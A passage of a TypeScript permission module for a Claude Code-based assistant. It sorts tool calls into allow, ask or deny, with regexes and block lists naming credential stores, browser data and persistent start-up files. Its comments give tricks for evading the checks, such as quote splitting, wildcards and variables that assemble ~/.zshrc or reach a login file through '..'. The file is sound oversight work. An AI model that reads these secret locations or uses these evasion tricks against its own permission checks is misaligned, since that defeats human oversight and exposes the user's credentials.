import { lstatSync, realpathSync } from "node:fs";
import { homedir } from "node:os";
import { dirname, isAbsolute, relative, resolve, sep } from "node:path";
import { SERVER_NAME } from "./McpServer";
import { type QbdcodeGuard, qbdcodeDeniesGlob, qbdcodeDeniesRead } from "./qbdcodeGuard";
import { type ShellWord, shellSegments } from "./shellWords";

/**
 * Claude Code tools that run with no card and never reach the approve tool. They can't read files or reach the
 * network with your data, so nothing about them needs checking. Everything else goes through permissionNeed.
 */
export const READ_TOOLS = ["WebSearch", "TodoWrite", "ToolSearch", "BashOutput", "KillShell", "ListMcpResourcesTool", "ReadMcpResourceTool"];

/**
 * Connectors that draw diagrams somewhere other than the chat. Asked for a diagram on 12/11, RyanBot first called
 * Mermaid Chart (63,000 characters back, then PNG files the chat can't show); with that one tool blocked it went to
 * draw.io and replied with a link. So whole servers are blocked (a bare server name covers all its tools), plus
 * Figma's diagram tool, and DIAGRAM_TOOL catches any diagram connector added later. Defined before BLOCKED_TOOLS,
 * which spreads it.
 */
export const DIAGRAM_SERVICES = ["mcp__claude_ai_Mermaid_Chart", "mcp__claude_ai_draw_io", "mcp__claude_ai_Figma__generate_diagram"];

/**
 * Claude Code tools RyanBot never gets: ones that only make sense inside its own terminal or another app, Task,
 * because a helper agent's tool calls have not been shown to come back through the Allow card, and every outside
 * diagram service (DIAGRAM_SERVICES). The chat draws ```mermaid itself.
 */
export const BLOCKED_TOOLS = [
  "AskUserQuestion",
  "EnterPlanMode",
  "ExitPlanMode",
  "CronCreate",
  "CronDelete",
  "CronList",
  "DesignSync",
  "EnterWorktree",
  "ExitWorktree",
  "ListAgents",
  "PublishPlugin",
  "PushNotification",
  "RemoteTrigger",
  "ReportFindings",
  "ScheduleWakeup",
  "SendMessage",
  "ShareOnboardingGuide",
  "Workflow",
  "McpTaskCheck",
  "Task",
  ...DIAGRAM_SERVICES,
  `mcp__${SERVER_NAME}__approve`,
];

/** A connector tool whose name says it draws diagrams. */
const DIAGRAM_TOOL = /^mcp__.*(diagram|draw_?io|mermaid|plantuml|lucid)/i;

/** What RyanBot reads when it tries one anyway. */
const DIAGRAM_REFUSAL =
  "Diagram services are switched off here. Write the diagram as a fenced ```mermaid block in your reply: the chat draws it as a picture in QbDVision's colours.";

/** Claude Code tools that write a file named by file_path or notebook_path. */
const FILE_TOOLS = new Set(["Write", "Edit", "MultiEdit", "NotebookEdit"]);

/** Claude Code tools that read files, which run with no card unless they touch a secret or search the whole home folder. */
const FILE_READ_TOOLS = new Set(["Read", "Glob", "Grep", "LS", "NotebookRead"]);

/** Time Center tools that set up or cancel recurring runs, which a recurring run may not do to itself. */
const SCHEDULE_TOOLS = new Set([`mcp__${SERVER_NAME}__schedule_task`, `mcp__${SERVER_NAME}__cancel_task`]);

/**
 * Files that change how RyanBot or Claude Code behaves (its SOUL.md, and the CLAUDE.md, CLAUDE.local.md or AGENTS.md
 * Claude Code reads in any folder), so writing one shows a card even in RyanBot's folder and in YOLO.
 */
const STEERING_FILE = /^(SOUL|AGENTS|CLAUDE)(\.local)?\.md$/i;

/**
 * A connector tool whose name starts with one of these words only reads. The word must end there (an underscore, a
 * capital letter or the end of the name), so "getaway_send" doesn't count as "get".
 */
const READ_VERB = /^(get|list|search|read|fetch|query|find|describe|download|view|lookup|whoami|retrieve|count|preview|executeRead)(?=_|[A-Z]|$)/;

/** Connector tools YOLO runs although their names don't start with a read verb ("server__tool"): they only read free/busy times. */
const YOLO_CONNECTOR_READS = new Set(["claude_ai_Google_Calendar__suggest_time"]);

/**
 * Places that hold passwords, keys and logins. Reading them always shows a card. One part of a login folder is
 * exempt: the tool-results folder of RyanBot's own sessions, where Claude Code saves a tool's output when it is too
 * long to show (a CircleCI log, say) and then reads it back. Only a file directly in it, never `..`; writing there
 * still asks (PERSISTENT_PATH), and a named file that is a link asks (linkedToolResult). `.circleci` asks wherever it
 * is, since `~/.circleci/cli.yml` holds the CircleCI token and the home folder has too many spellings to recognise
 * (`~/./`, `$HOME//`, `~ryan`, `/System/Volumes/Data/Users/…`, a bare `cd`); a named file in a repo's `.circleci`
 * other than `cli.yml` (`.circleci/config.yml`) runs.
 */
const SECRET_PATH = {
  /**
   * Whether the text names a secret place, once `//` and `/./` are squeezed out of its paths (`~/.qbdcode//x`).
   * @param text A command, a word or a path.
   * @returns Whether it names one.
   */
  test(text: string): boolean {
    return SECRET_PATTERN.test(text.replace(/\/(?:\.\/)+/g, "/").replace(/\/{2,}/g, "/"));
  },
};

/**
 * The pattern behind SECRET_PATH. The `.qbdcode` and `.claude` folders themselves count (a `grep -r` of either reads
 * every login under it); files inside them that aren't logins don't.
 */
const SECRET_PATTERN =
  /(^|[\s/'"=:])(\.qbdcode(?=\/?(?:$|[\s'";|&)]))|\.claude(?=\/?(?:$|[\s'";|&)]))|\.ssh|\.aws|\.gnupg|\.config\/gh|\.netrc|\.env[^\s/'"]*|\.envrc|\.docker\/config\.json|\.kube|\.npmrc|\.pypirc|\.git-credentials|\.password-store|\.credentials\.json|\.claude\.json|\.qbdcode\/claude-accounts(?!\/[^\s/'"]+\/projects\/[^\s/'"]*-RyanBot\/[0-9a-f-]{36}\/tool-results(?:\/(?!\.\.?(?=$|[\s'";|&)]))[^\s/'";|&)]+)?(?=$|[\s'";|&)]))|\.config\/gcloud|\.azure|\.config\/op|\.config\/hub|\.pgpass|\.vault-token|\.cargo\/credentials(\.toml)?|id_(rsa|dsa|ecdsa|ed25519)(_sk)?|\.terraform\.d|\.terraformrc|\.circleci(?!\/(?!cli\.yml(?=$|[\s'";|&)]))[^\s/'"*?[;|&)]+(?=$|[\s'";|&)]))|\.yarnrc(\.yml)?|\.config\/(netlify|vercel|heroku|stripe|doctl|configstore|hcloud|flyctl)|\.fly|\.vercel|\.netlify|\.boto|\.s3cfg|\.my\.cnf|\.(zsh|bash|psql|mysql|node_repl|python)_history|Library\/Messages|Library\/Mail|Library\/Keychains|Library\/Cookies|Library\/Safari|Library\/Application Support\/(Google\/Chrome|Microsoft Edge|BraveSoftware|Firefox|Arc))(?=$|[\s/'"])/i;

/** Browser tools that only look or move around, never type or click. */
const BROWSER_READS = new Set([
  "browser_navigate",
  "browser_navigate_back",
  "browser_snapshot",
  "browser_take_screenshot",
  "browser_console_messages",
  "browser_network_requests",
  "browser_network_request",
  "browser_wait_for",
  "browser_find",
  "browser_hover",
  "browser_resize",
  "browser_tabs",
]);

/** The Claude in Chrome server, which drives Ryan's own logged-in Chrome. */
const CHROME_SERVER = "claude-in-chrome";

/** Claude in Chrome tools that only say what's connected and open, which even a scheduled run may call. */
const CHROME_STATUS = new Set(["tabs_context_mcp", "list_connected_browsers"]);

/**
 * Claude in Chrome tools that only look, never type, click or run a script. `navigate` is checked separately
 * (chromeNavigateLooks), since opening an address in a signed-in browser can do something.
 */
const CHROME_READS = new Set([
  ...CHROME_STATUS,
  // Opens an empty tab; it takes no address.
  "tabs_create_mcp",
  "read_page",
  "get_page_text",
  "find",
  "read_console_messages",
  "read_network_requests",
]);

/** What Claude in Chrome's `computer` tool may do without a card: look and scroll, never click or type. */
const CHROME_LOOKS = new Set(["screenshot", "scroll", "scroll_to", "wait", "zoom", "hover"]);

/** Shell commands that only look, which run without a card when nothing in the command writes. */
const READ_COMMANDS = new Set([
  "ls",
  "cat",
  "head",
  "tail",
  "wc",
  "file",
  "stat",
  "du",
  "df",
  "pwd",
  "echo",
  "which",
  "whoami",
  "date",
  "uname",
  "sw_vers",
  "ps",
  "mdfind",
  "mdls",
  "grep",
  "rg",
  "find",
  "sort",
  "cut",
  "tr",
  "jq",
  "system_profiler",
  "pmset",
  "lsof",
  "top",
  "uptime",
  "defaults",
]);

/**
 * Characters a command may use outside quotes. Everything the shell treats specially is missing: redirects, `$`,
 * backticks, `;`, `&`, globs, brackets, braces, parentheses, `!` and backslashes.
 */
const PLAIN_CHAR = /^[A-Za-z0-9_.\/,:@%+=~-]$/;

/** What happens to a tool call that asked for permission. */
export type PermissionNeed = { kind: "allow" } | { kind: "ask" } | { kind: "deny"; message: string };

/** What decides a tool call: where RyanBot's folder is, whether anyone's there, and what you allowed in this chat. */
export interface PermissionContext {
  workspaceDir: string;
  /** A recurring task started it, so nobody can press Allow. */
  scheduled: boolean;
  /** Tools you chose "Always allow in this chat" for. */
  allowedInChat: ReadonlySet<string>;
  /** Commands you chose "Always allow" for, kept across chats, e.g. "gh pr view". */
  alwaysCommands: readonly string[];
  /** The chat is in YOLO: everything runs without a card except what other people would see and secrets. */
  yolo?: boolean;
  /**
   * QbDCode's guard, when it is installed. With it, YOLO works as QbDCode does (Ryan, 2026-12-09: "exactly QbDCode"):
   * everything runs except what the guard refuses and the files QbDCode won't read. Without it, YOLO's own stricter
   * allow-list decides.
   */
  guard?: QbdcodeGuard | null;
}

/** What a program's "Always allow" rules may cover. */
interface RuleProgram {
  /** How many subcommand words a rule has: 2 for gh ("pr view"), 1 for git ("log"). */
  depth: 1 | 2;
  /** The only subcommands that can get a rule, as words joined by a space. All of them only look. */
  only: readonly string[];
  /** Long options (without "--") that write files or run code; a command using one, or any prefix of one, still asks. */
  longFlags?: readonly string[];
  /** Short options or other arguments that do the same. */
  shortFlags?: RegExp;
}

/**
 * The only commands that can be always allowed: a fixed list of look-only subcommands of a few tools. Anything else
 * (a shell, an interpreter, curl, ssh, make, a subcommand that changes things or runs extensions and plugins) always
 * asks. A list of what's allowed, not of what isn't: two reviews broke the deny-list version
 * (see PROGRESS.md Dead ends, 2026-12-04).
 */
const RULE_PROGRAMS: Readonly<Record<string, RuleProgram>> = {
  gh: {
    depth: 2,
    only: [
      "pr view",
      "pr diff",
      "pr list",
      "pr checks",
      "pr status",
      "issue view",
      "issue list",
      "issue status",
      "run view",
      "run list",
      "repo view",
      "release view",
      "release list",
      "workflow view",
      "workflow list",
      "search prs",
      "search issues",
      "search code",
      "search repos",
      "search commits",
    ],
    // `--` hands the rest to git, which can plant config; `gh … --web` only opens a page, so it's fine.
    shortFlags: /^--$/,
  },
  git: {
    depth: 1,
    only: ["status", "log", "diff", "show", "blame", "shortlog", "describe", "rev-parse", "ls-files", "grep"],
    longFlags: ["output", "open-files-in-pager", "ext-diff", "textconv", "exec-path", "git-dir", "work-tree", "config-env", "upload-pack", "receive-pack", "exec", "paginate"],
    // -O runs a program (git grep), also inside a bundle like -iOcmd or -1Ocmd.
    shortFlags: /^-[^-]*O/,
  },
  // A user/tap/name formula makes brew add someone's tap and run its Ruby.
  brew: { depth: 1, only: ["info", "list", "search", "outdated", "deps", "uses", "desc", "config", "leaves"], shortFlags: /\/.*\// },
  // No options at all: some (--pnpmfile, --userconfig) load code or config from a file.
  npm: { depth: 1, only: ["view", "info", "ls", "list", "outdated", "why", "search", "whoami"], shortFlags: /^-/ },
  pnpm: { depth: 1, only: ["view", "info", "ls", "list", "outdated", "why", "search", "whoami"], shortFlags: /^-/ },
};

/** Shells, which run the command in `-c '…'`, so the secret and persistent-file checks look inside it. */
const SHELLS = new Set(["sh", "bash", "zsh", "dash", "ksh", "fish", "csh", "tcsh"]);

/** Words that run the rest of the command (`sudo git push`, `xargs git`); the program is what follows. */
const WRAPPERS = new Set(["env", "sudo", "doas", "nohup", "time", "nice", "command", "builtin", "exec", "xargs", "timeout", "caffeinate", "arch", "stdbuf", "then", "do", "else", "elif", "if", "while", "until", "!", "{", "}"]);

/** A wrapper's options that take a value, so the value isn't mistaken for the program. */
const WRAPPER_VALUE_FLAGS: Readonly<Record<string, readonly string[]>> = {
  xargs: ["-I", "-J", "-n", "-P", "-L", "-s", "-E", "-d", "-a", "-R", "-S"],
  nice: ["-n"],
  sudo: ["-u", "-g", "-C", "-D", "-h", "-p", "-U", "-r", "-t"],
  env: ["-u", "-C", "-P"],
  arch: ["-arch"],
};

/** git settings that run programs, rewrite where it fetches and pushes, or hide another command behind an alias. */
const GIT_RISKY_CONFIG =
  /^(alias\.|extensions\.|core\.(hookspath|sshcommand|fsmonitor|pager|editor|gitproxy|askpass|worktree)|credential\.|url\.|remote\..*\.(url|pushurl|receivepack|uploadpack|vcs|proxy)|sendemail\.|include\.|includeif\.|filter\.|diff\.external|diff\..*\.(textconv|command)|difftool\.|mergetool\.|merge\..*\.driver|sequence\.editor|pager\.|interactive\.difffilter|gpg\.|init\.templatedir|submodule\.|protocol\.|http\.|uploadpack\.|receivepack\.|web\.browser|browser\.|man\.|trailer\.|ssh\.|instaweb\.)/i;

/** Package-manager subcommands that publish, log in or change who owns a package. */
const PUBLISH_WORDS = new Set(["publish", "unpublish", "deprecate", "adduser", "login", "owner", "dist-tag", "release", "deploy", "upload", "push", "trunk", "yank"]);

/** Cloud actions that only look. */
const CLOUD_READ_ACTION = /^(describe|list|get|ls|head|wait|show|logs|top|explain|version|plan|validate|fmt|output|lookup|search|filter|scan|query|batch-get|select|status|history|whoami|tail|can-i|init|current-context|view)(-|$)/;

/** Cloud actions that change something; any of them anywhere in the command makes it ask, even after a read word. */
const CLOUD_WRITE_ACTION =
  /^(create|delete|put|update|modify|terminate|run|start|stop|reboot|attach|detach|associate|disassociate|remove|add|set|reset|enable|disable|import|export|copy|cp|mv|rm|sync|invoke|send|publish|tag|untag|register|deregister|deploy|restore|rotate|revoke|authorize|accept|reject|cancel|submit|upload|apply|replace|change|execute|exec|patch|scale|rollout|drain|cordon|edit|label|annotate|expose|destroy|install|uninstall|upgrade|rollback|push|ssh|scp|proxy|port-forward|login|resize|move|rename|purge|access|import|taint|untaint|force-unlock|state|rb|mb|subscribe|unsubscribe|confirm|invalidate|wipe|kill|abort|flush|empty|promote|failover|signal|respond|complete|retry|release|allocate|request|issue|renew|merge|batch-(?!get)[a-z]+|debug|connect|reset|logout|recover|share|grant|deny|allow|approve)(-|$)/;

/** Cloud reads that return stored secrets, which ask even though they only look. */
const CLOUD_SECRET = /secret|password|credential|token|decrypt|keyvault|kms/i;

/** Files that change how RyanBot or Claude Code behaves, or run by themselves later. YOLO still asks before writing them. */
const PERSISTENT_PATH = new RegExp(
  [
    // Folders whose files run by themselves or steer an agent or editor.
    // Anything inside a git folder, a bare repo's included (`repo.git/hooks`, `.git/config`, `.git/modules/x/hooks`).
    String.raw`(^|\/)[^/]*\.git\/`,
    // Folders whose files run by themselves or steer an agent or editor. RyanBot's saved tool output under .qbdcode
    // is included: Claude Code writes it, RyanBot only reads it, and a link written there could lead to settings.json.
    String.raw`(^|\/)(\.husky|LaunchAgents|LaunchDaemons|Library\/StartupItems|\.claude|\.qbdcode|\.codex|\.gemini|\.cursor|\.windsurf|\.continue|\.clinerules|\.amazonq|\.config\/(git|fish|zsh|nvim|gh|direnv|karabiner|autostart)|\.vscode|\.idea|\.oh-my-zsh|\.zsh|\.zfunc|\.vim|\.emacs\.d|\.hammerspoon|\.ipython\/[^/]+\/startup|\.config\/go|Library\/Application Support\/(Code|Cursor|Windsurf|VSCodium|Code - Insiders)\/User|Library\/Application Support\/(go|Time Center))(\/|$)`,
    // Single files: shell and tool start-up files, agent instructions, MCP servers, git's config.
    String.raw`(^|\/)\.(zshrc|zprofile|zshenv|zlogin|zlogout|bashrc|bash_profile|bash_login|bash_aliases|bash_logout|profile|kshrc|inputrc|gitconfig|vimrc|gvimrc|exrc|nanorc|tmux\.conf|screenrc|ssh\/(config|rc|environment)|curlrc|wgetrc|npmrc|yarnrc(\.yml)?|gemrc|pythonrc(\.py)?|irbrc|pryrc|psqlrc|sqliterc|lldbinit|gdbinit|emacs|envrc|mcp\.json|cursorrules|windsurfrules|aider[^/]*|pre-commit-config\.yaml)$`,
    String.raw`(^|\/)\.git\/(.+\/)?(config(\.worktree)?|info\/attributes)$|(^|\/)(SOUL|AGENTS|CLAUDE|GEMINI|CONVENTIONS)(\.local)?\.md$|(^|\/)\.github\/(copilot-instructions\.md|instructions\/)`,
    // Python start-up hooks: a .pth file or sitecustomize in site-packages runs on every interpreter start.
    String.raw`site-packages\/([^/]+\.pth|(site|user)customize\.py)$|(^|\/)(site|user)customize\.py$`,
    // Folders on PATH: a file there replaces a program RyanBot and you run (git, gh, claude).
    String.raw`^\/(opt\/homebrew|usr\/local|opt\/local)\/s?bin\/|(^|\/)(\.local|\.cargo|\.bun|\.deno|\.volta|\.npm-global|go|\.pyenv\/shims|\.rbenv\/shims|\.nvm\/versions\/[^/]+\/[^/]+)\/bin\/|^(~|\/Users\/[^/]+)\/bin\/`,
  ].join("|"),
  "i",
);

/** A connector tool name word that acts where other people see it. */
const CONNECTOR_OUTWARD_WORDS = new Set([
  "send", "share", "unshare", "post", "publish", "forward", "reply", "invite", "submit", "transition", "assign", "comment", "approve", "reject",
  "respond", "merge", "transfer", "grant", "revoke", "broadcast", "notify", "trigger", "execute", "run", "invoke", "deploy", "rollback", "react",
]);

/** A connector tool name word that changes something; a read tool's name can't contain one (`getAndDelete`). */
const CONNECTOR_ACTION_WORDS = new Set([
  ...CONNECTOR_OUTWARD_WORDS,
  "create", "update", "delete", "remove", "trash", "untrash", "edit", "write", "move", "archive", "add", "set", "upload", "close", "modify", "patch",
  "put", "insert", "append", "mark", "schedule", "copy", "rename", "clear", "spam", "unspam", "restore", "import", "start", "stop", "enable",
  "disable", "apply", "change", "cancel", "complete", "resolve", "attach", "detach", "link", "unlink", "pin", "unpin", "star", "upsert", "save",
  "sync", "replace", "manage", "use", "record", "certify", "uncertify", "or", "and",
]);

/** Words in a connector tool name that mean it only touches your own drafts and mail labels, which nobody else sees. */
const CONNECTOR_PRIVATE_WORDS = new Set(["draft", "drafts", "label", "labels", "unlabel"]);

/** A word that can be part of a rule after the program: a subcommand like "pr" or "view", not an argument. */
const SUBCOMMAND = /^[a-z][a-z0-9-]*$/;

/** Throwing output away or joining it to the other stream, which writes no file: `2>&1`, `>/dev/null`, `&>/dev/null`. */
const HARMLESS_REDIRECT = /^(?:[12]?>>?|&>)(?:&[12]|\/dev\/null)(?=[\s;|&]|$)/;

/**
 * Decides a tool call Claude Code asked about: looking is allowed, writing notes in RyanBot's own folder is allowed,
 * and anything else that changes something needs a card. A scheduled run can't show one, so it's refused there, and
 * "Always allow in this chat" doesn't carry into it.
 * @param toolName The tool, as Claude Code names it.
 * @param input Its input.
 * @param context RyanBot's folder, whether it's a scheduled run, and what you allowed in this chat.
 * @returns Allow, ask, or deny with the reason RyanBot reads.
 */
export function permissionNeed(toolName: string, input: Record<string, unknown>, context: PermissionContext): PermissionNeed {
  // Before YOLO: a diagram drawn elsewhere never shows in the chat, whatever the chat allows.
  if (DIAGRAM_TOOL.test(toolName)) {
    return { kind: "deny", message: DIAGRAM_REFUSAL };
  }
  if (context.scheduled && SCHEDULE_TOOLS.has(toolName)) {
    return { kind: "deny", message: "A scheduled run can't set up or cancel scheduled tasks. Say in your report what you would change, so Ryan can ask." };
  }
  // His Chrome is signed in to everything and he may be using it: nobody watching means hands off.
  if (context.scheduled && toolName.startsWith(`mcp__${CHROME_SERVER}__`) && !CHROME_STATUS.has(toolName.slice(CHROME_SERVER.length + 7))) {
    return { kind: "deny", message: "A scheduled run doesn't use Ryan's own Chrome. Use the Playwright browser tools for public pages, or say in your report what you'd look at." };
  }
  if (looksOnly(toolName, input) || writesInside(toolName, input, context.workspaceDir)) {
    return { kind: "allow" };
  }
  // A command you said to always allow runs in a scheduled run too: that answer was given ahead of time.
  if (toolName === "Bash" && commandAllowed(String(input.command ?? ""), context.alwaysCommands)) {
    return { kind: "allow" };
  }
  // YOLO also covers a scheduled run whose chat is in YOLO; what it still won't do alone is refused below.
  // A scheduled run has nobody watching, so it keeps YOLO's stricter rules even when QbDCode's guard is installed.
  const useGuard = context.guard && !context.scheduled;
  if (context.yolo === true && (useGuard ? qbdcodeAllows(context.guard!, toolName, input, context.workspaceDir) : yoloAllows(toolName, input))) {
    return { kind: "allow" };
  }
  if (context.scheduled) {
    return {
      kind: "deny",
      message: "This is a scheduled run, so nobody is here to approve changes. Don't do it; say in your report what you would do, so Ryan can ask.",
    };
  }
  if (canAlwaysAllow(toolName) && context.allowedInChat.has(toolName)) {
    return { kind: "allow" };
  }
  return { kind: "ask" };
}

/**
 * What YOLO lets run when QbDCode's guard is installed: everything QbDCode lets run under bypassPermissions. A command
 * asks only when the guard would refuse it (wiping a drive or home folder, force-pushing, sending a .env or keys off
 * the Mac, download-and-run, printing a .env…), and a read asks only for a file QbDCode never reads (.env, keys,
 * credential files). Edits, connector tools and the browser all run. Only guard.js and QbDCode's settings deny list
 * are copied; its other hooks (edit-guard, commit-guard, secret-mask…) are not. A guard that throws asks.
 * @param guard QbDCode's guard.
 * @param toolName The tool.
 * @param input Its input.
 * @param cwd The folder commands run in.
 * @returns Whether it runs without a card.
 */
export function qbdcodeAllows(guard: QbdcodeGuard, toolName: string, input: Record<string, unknown>, cwd: string): boolean {
  if (toolName === "Bash") {
    try {
      return guard.commandProblem(String(input.command ?? ""), cwd) === null;
    } catch {
      return false;
    }
  }
  if (FILE_READ_TOOLS.has(toolName)) {
    const paths = [input.file_path, input.notebook_path, input.path].filter((value): value is string => typeof value === "string");
    if (paths.some((path) => qbdcodeDeniesRead(path) || qbdcodeDeniesRead(realPath(path)))) {
      return false;
    }
    // Glob's `pattern` and Grep's `glob` pick the files searched, so they mustn't reach a denied file either.
    const globs = toolName === "Glob" ? [input.pattern] : [input.glob];
    return !globs.some((glob) => typeof glob === "string" && qbdcodeDeniesGlob(glob));
  }
  if (toolName === `mcp__${CHROME_SERVER}__navigate` && typeof input.url === "string" && chromeOddAddress(input.url)) {
    return false;
  }
  return true;
}

/**
 * Whether a card for this tool may offer "Always allow in this chat". Only connector tools qualify: their name says
 * what they do (send this email, create that event). Commands, file writes and browser clicks each do something
 * different every time, so allowing the tool once would allow anything.
 * @param toolName The tool.
 * @returns Whether "always" can be offered.
 */
export function canAlwaysAllow(toolName: string): boolean {
  const parts = /^mcp__(.+?)__(.+)$/.exec(toolName);
  return parts !== null && parts[1] !== "playwright" && parts[1] !== CHROME_SERVER && parts[1] !== SERVER_NAME;
}

/**
 * What YOLO lets run without a card: everything except what other people would see (pushing, posting, sending,
 * publishing, changing shared cloud resources, a connected account's send/create/update tools) and anything that
 * names a place holding passwords or keys, or writes a file that changes how RyanBot behaves or runs by itself later.
 * Time Center's own send tools still make approval cards either way. Commands are read the way the shell reads them,
 * and anything only known when it runs (a variable, `$(…)`, inline `python -c` code) asks. A script file that posts
 * by itself isn't caught; that's YOLO's bargain.
 * @param toolName The tool.
 * @param input Its input.
 * @returns Whether it runs without asking in a YOLO chat.
 */
export function yoloAllows(toolName: string, input: Record<string, unknown>): boolean {
  if (toolName === "Bash") {
    return yoloCommandRuns(String(input.command ?? ""));
  }
  if (FILE_READ_TOOLS.has(toolName)) {
    return readsSafely(toolName, input);
  }
  if (FILE_TOOLS.has(toolName)) {
    const paths = [input.file_path, input.notebook_path].filter((value): value is string => typeof value === "string").flatMap((path) => [path, realPath(path)]);
    return !paths.some((path) => SECRET_PATH.test(path) || SECRET_PATH.test(` ${path}`) || PERSISTENT_PATH.test(path));
  }
  // A tool YOLO doesn't know about yet asks.
  const parts = /^mcp__(.+?)__(.+)$/.exec(toolName);
  if (!parts) {
    return false;
  }
  const [, server, tool] = parts;
  if (server === "playwright" || server === "fetch" || server === SERVER_NAME) {
    return true;
  }
  // This stricter YOLO (no QbDCode guard, or a scheduled run) only lets Chrome look: it is signed in to everything.
  if (server === CHROME_SERVER) {
    return looksOnly(toolName, input);
  }
  return connectorReads(tool) || connectorPrivate(server, tool) || YOLO_CONNECTOR_READS.has(`${server}__${tool}`);
}

/**
 * Where a path really leads once links are followed, for the folders that exist (a link to ~/Library makes
 * /tmp/L/LaunchAgents/x.plist a LaunchAgent). `~` stands for the home folder.
 * @param path A path as written.
 * @returns The real path, or the path unchanged when it isn't absolute or can't be resolved.
 */
function realPath(path: string): string {
  const full = path === "~" || path.startsWith("~/") ? `${homedir()}${path.slice(1)}` : path;
  if (!isAbsolute(full)) {
    return path;
  }
  try {
    let probe = full;
    while (!exists(probe) && dirname(probe) !== probe) {
      probe = dirname(probe);
    }
    return resolve(realpathSync(probe), relative(probe, full));
  } catch {
    return path;
  }
}

/**
 * Whether a connector tool only reads: its name starts with a read verb and no word in it changes anything, so
 * `get_or_create` and `getAndDelete` don't count.
 * @param tool The tool's name without the mcp__server__ part.
 * @returns Whether it only reads.
 */
export function connectorReads(tool: string): boolean {
  if (tool === "executeRead") {
    return true;
  }
  return READ_VERB.test(tool) && !nameWords(tool).some((word) => CONNECTOR_ACTION_WORDS.has(word));
}

/**
 * Whether a connector tool only touches your own email drafts and mail labels, which nobody else sees, and nothing in
 * its name sends or shares (`send_draft` doesn't count). Only on a mail connector: a GitHub draft pull request or a
 * Linear label is seen by others.
 * @param server The connector, e.g. claude_ai_Gmail.
 * @param tool The tool's name without the mcp__server__ part.
 * @returns Whether it's private.
 */
function connectorPrivate(server: string, tool: string): boolean {
  const words = nameWords(tool);
  return /mail/i.test(server) && words.some((word) => CONNECTOR_PRIVATE_WORDS.has(word)) && !words.some((word) => CONNECTOR_OUTWARD_WORDS.has(word));
}

/**
 * @param tool A tool name in snake_case, camelCase or kebab-case.
 * @returns Its words, in lower case.
 */
function nameWords(tool: string): string[] {
  return tool
    .replace(/([a-z0-9])([A-Z])/g, "$1_$2")
    .toLowerCase()
    .split(/[_\-.\s]+/)
    .filter((word) => word !== "");
}

/**
 * Whether a shell command names a place holding passwords or keys: as written, with quotes taken off (`~/.s''sh`),
 * split across a `cd` (`cd ~/.config && cat gh/hosts.yml`), behind a wildcard in a dot-folder (`cat ~/.a?s/credentials`),
 * inside `bash -c '…'`, or reading the keychain with `security`.
 * @param command The command line.
 * @returns Whether it should still ask in YOLO.
 */
export function touchesSecret(command: string): boolean {
  if (SECRET_PATH.test(command) || DOT_FOLDER_WILDCARD.test(command.replace(TRASH_PATH, (path) => (inTrash(path) ? "" : path)))) {
    return true;
  }
  const folders: string[] = [];
  for (const segment of shellSegments(command)) {
    // `~/{.ssh,.zshrc}` names `~/.ssh` once the shell expands it; a list that can't be expanded asks anyway.
    const words = expandBraces(segment) ?? segment;
    const start = programIndex(words);
    if (typeof start === "number" && !words[start].dynamic) {
      if (baseName(words[start].text) === "security") {
        return true;
      }
      const inner = innerCommand(words, start);
      if (inner !== null && touchesSecret(inner)) {
        return true;
      }
    }
    for (let index = 0; index < words.length; index += 1) {
      const text = words[index].text;
      if ((text === "cd" || text === "pushd" || text === "-C") && words[index + 1]) {
        // From inside a login folder (even RyanBot's own tool output) a later `cd ..` or `cat ../x` reaches the login.
        if (/\.qbdcode\/claude-accounts/i.test(words[index + 1].text)) {
          return true;
        }
        folders.push(words[index + 1].text.replace(/\/+$/, ""));
        continue;
      }
      // `HEAD:gh/hosts.yml` or `--file=gh/hosts.yml`: each part after a `:` or `=` can be a path too.
      const parts = [text, ...text.split(/[:=]/)];
      if (parts.some((part) => SECRET_PATH.test(` ${part}`) || (DOT_FOLDER_WILDCARD.test(part) && !inTrash(part)))) {
        return true;
      }
      // A wildcard that can match a hidden name (`.en?`, `~/.ss?`, `[.]ssh`) could stand for any secret place.
      // A wildcard inside Library (`~/Library/Message?/chat.db`) could stand for Messages, Mail or Keychains.
      if (words[index].glob && (text.split("/").some((part) => /[*?[]/.test(part) && /^[.[]/.test(part)) || /Library\//.test(text))) {
        return true;
      }
      // A hidden home path finished only when it runs (`~/.$(printf ss)h/…`) could be any secret place.
      // `"$d/.git"` is not in the home folder, so it still runs.
      if (words[index].dynamic && /(~|\/Users\/[^/\s]+)\/\./.test(text)) {
        return true;
      }
      if (folders.some((folder) => parts.some((part) => SECRET_PATH.test(`${folder}/${part}`)))) {
        return true;
      }
    }
  }
  return false;
}

/** A wildcard inside a hidden folder in the home folder, which could stand for any secret place. */
const DOT_FOLDER_WILDCARD = /(~|\$HOME|\$\{HOME\}|\/Users\/[^/\s]+)\/\.[^\s]*[*?[]/;

/** A path in the Trash written in a command, up to the next space, quote or shell separator. */
const TRASH_PATH = /(~|\$HOME|\$\{HOME\}|\/Users\/[^/\s]+)\/\.Trash\/[^\s;|&"'()<>]*/g;

/**
 * Whether a path stays inside the Trash (`~/.Trash/Snagit*`), which holds only things you deleted. A `..` or another
 * hidden name after it could lead out, so those don't count.
 * @param path The path as written.
 * @returns Whether it is in the Trash.
 */
function inTrash(path: string): boolean {
  const match = /^(~|\$HOME|\$\{HOME\}|\/Users\/[^/\s]+)\/\.Trash\/(.*)$/.exec(path);
  return match !== null && !match[2].split("/").some((part) => part === ".." || /^[.[]/.test(part));
}

/**
 * Whether a shell command runs without a card in YOLO. A list of what's allowed, not of what isn't (two reviews broke
 * the deny-list versions, see PROGRESS.md Dead ends 2026-12-07): every simple command in it, including those inside
 * `$(…)` and `bash -c '…'`, must be a known local program used in a known way (git status/commit/fetch, npm test,
 * ls, grep, node on a file…). Anything else asks, as do secrets and writes to files that run by themselves later.
 * @param command The command line.
 * @returns Whether it runs without asking.
 */
export function yoloCommandRuns(command: string): boolean {
  const filled = fillVariables(command);
  if (TRANSFORMED_VARIABLE.test(command) || touchesSecret(command) || writesPersistent(command) || touchesSecret(filled) || writesPersistent(filled) || linkedToolResult(filled)) {
    return false;
  }
  return shellSegments(command).every((words) => segmentRuns(words));
}

/**
 * A `${…}` that does more than name a variable (`${x%%/projects*}`, `${q:-.zshrc}`, `${!ref}`, `${#x}`): what it
 * becomes is only known when it runs, so it can turn an allowed path into a login or a start-up file. It asks.
 */
const TRANSFORMED_VARIABLE = /\$\{(?![A-Za-z_][A-Za-z0-9_]*\})/;

/**
 * The command with each variable set in it (`F=…`, `for f in …`) replaced by its value where it's used, so a path
 * built up in variables is checked whole: `a=~/.zs; b=hrc; cp x $a$b` writes ~/.zshrc, and `D=<tool-results>;
 * cat $D/../../.credentials.json` reads a login. A variable set more than once stands for all its values.
